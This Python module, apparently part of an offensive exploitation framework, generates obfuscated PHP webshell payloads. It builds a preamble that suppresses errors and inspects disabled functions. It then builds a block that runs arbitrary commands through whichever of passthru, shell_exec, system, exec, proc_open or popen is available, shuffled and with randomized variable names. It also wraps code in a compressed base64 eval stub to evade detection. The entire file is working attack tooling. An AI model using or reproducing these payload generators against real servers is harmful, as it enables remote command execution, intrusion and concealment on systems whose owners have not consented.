import base64
import random
import zlib

from libs.random_identifier import RandomIdentifierGenerator


class PHPPayload:
    """Mixin that provides PHP payload generation helpers as instance methods."""

    @staticmethod
    def preamble(options):
        """Generate a PHP webshell bootstrap preamble with obfuscated variable names."""
        if options is None:
            options = {}

        vars_generator = options.get("vars_generator") or RandomIdentifierGenerator(language="php")
        dis = options.get("disabled_varname") or vars_generator["disabled_varname"]
        if not dis.startswith("$"):
            dis = f"${dis}"

        php_code = [
            "/*<?php /**/",
            "@error_reporting(0);@set_time_limit(0);@ignore_user_abort(1);@ini_set('max_execution_time',0);",
            f"{dis}" + "=@ini_get('disable_functions');",
            "if(!empty(" + dis + ")){",
            "   " + dis + "=preg_replace('/[, ]+/',','," + dis + ");",
            "   " + dis + "=explode(','," + dis + ");",
            "   " + dis + "=array_map('trim'," + dis + ");",
            "}else{",
            "   " + dis + "=array();",
            "}",
        ]
        return "\n".join(php_code)

    def php_preamble(self, options):
        """Generate a chunk of PHP preamble code."""
        return PHPPayload.preamble(options)

    @staticmethod
    def system_block(options: dict | None = None) -> str:
        """Generate a PHP code block that attempts command execution via available functions."""
        if options is None:
            options = {}

        vars_generator = options.get("vars_generator") or RandomIdentifierGenerator(language="php")

        cmd: str = options.get("cmd_varname") or vars_generator["cmd_varname"]
        dis: str = options.get("disabled_varname") or vars_generator["disabled_varname"]
        output: str = options.get("output_varname") or vars_generator["output_varname"]
        if not cmd.startswith("$"):
            cmd = f"${cmd}"
        if not dis.startswith("$"):
            dis = f"${dis}"
        if not output.startswith("$"):
            output = f"${output}"

        is_callable: str = vars_generator["is_callable_varname"]
        in_array: str = vars_generator["in_array_varname"]

        # Optional: embed a literal command into the generated PHP
        setup_lines: list[str] = []
        if options.get("cmd"):
            encoded = base64.b64encode(options["cmd"].encode()).decode()
            setup_lines.append(f"{cmd}=base64_decode('{encoded}');")

        setup_lines += [
            "if (FALSE!==stristr(PHP_OS,'win')){",
            f'  {cmd}={cmd}." 2>&1\\n";',
            "}",
            f"{is_callable}='is_callable';",
            f"{in_array}='in_array';",
        ]
        setup = "\n".join(setup_lines) + "\n"

        def _guard(func: str) -> str:
            """Inline availability check: callable and not in disabled list."""
            return f"if({is_callable}('{func}')&&!{in_array}('{func}',{dis}))"

        shell_exec = "\n".join(
            [
                _guard("shell_exec") + "{",
                f"  {output}=`{cmd}`;",
                "}else",
            ]
        )
        passthru = "\n".join(
            [
                _guard("passthru") + "{",
                "  ob_start();",
                f"  passthru({cmd});",
                f"  {output}=ob_get_contents();",
                "  ob_end_clean();",
                "}else",
            ]
        )
        system = "\n".join(
            [
                _guard("system") + "{",
                "  ob_start();",
                f"  system({cmd});",
                f"  {output}=ob_get_contents();",
                "  ob_end_clean();",
                "}else",
            ]
        )
        exec_block = "\n".join(
            [
                _guard("exec") + "{",
                f"  {output}=array();",
                f"  exec({cmd},{output});",
                f"  {output}=join(chr(10),{output}).chr(10);",
                "}else",
            ]
        )
        proc_open = "\n".join(
            [
                _guard("proc_open") + "{",
                f"  $handle=proc_open({cmd},array(array('pipe','r'),array('pipe','w'),array('pipe','w')),$pipes);",
                f"  {output}=NULL;",
                "  while(!feof($pipes[1])){",
                f"    {output}.=fread($pipes[1],1024);",
                "  }",
                "  @proc_close($handle);",
                "}else",
            ]
        )
        popen = "\n".join(
            [
                _guard("popen") + "{",
                f"  $fp=popen({cmd},'r');",
                f"  {output}=NULL;",
                "  if(is_resource($fp)){",
                "    while(!feof($fp)){",
                f"      {output}.=fread($fp,1024);",
                "    }",
                "  }",
                "  @pclose($fp);",
                "}else",
            ]
        )
        fail_block = "\n".join(
            [
                "{",
                f"  {output}=0;",
                "}",
            ]
        )

        exec_methods = [passthru, shell_exec, system, exec_block, proc_open, popen]
        random.shuffle(exec_methods)

        return setup + "\n".join(exec_methods) + "\n" + fail_block

    def php_system_block(self, options: dict | None = None) -> str:
        """Generate a chunk of PHP command execution code."""
        return PHPPayload.system_block(options)

    def exec_cmd(self, cmd: str) -> str:
        """Generate a full PHP payload that runs cmd using a shared identifier generator."""
        vars_generator = RandomIdentifierGenerator(language="php")
        preamble = self.php_preamble({"vars_generator": vars_generator})
        system = self.php_system_block({"vars_generator": vars_generator, "cmd": cmd})
        return f"{preamble}\n{system}\n"

    @staticmethod
    def create_exec_stub(php_code: str, wrap_in_tags: bool = True) -> str:
        """Compress and base64-encode PHP code into a self-extracting eval stub."""
        compressed = zlib.compress(php_code.encode())
        payload = base64.b64encode(compressed).decode()
        stub = f"eval(gzuncompress(base64_decode('{payload}')));"
        if wrap_in_tags:
            stub = f"<?php {stub} ?>"
        return stub

    def php_create_exec_stub(self, php_code: str, wrap_in_tags: bool = True) -> str:
        """Generate a compressed eval stub from raw PHP code."""
        return PHPPayload.create_exec_stub(php_code, wrap_in_tags=wrap_in_tags)
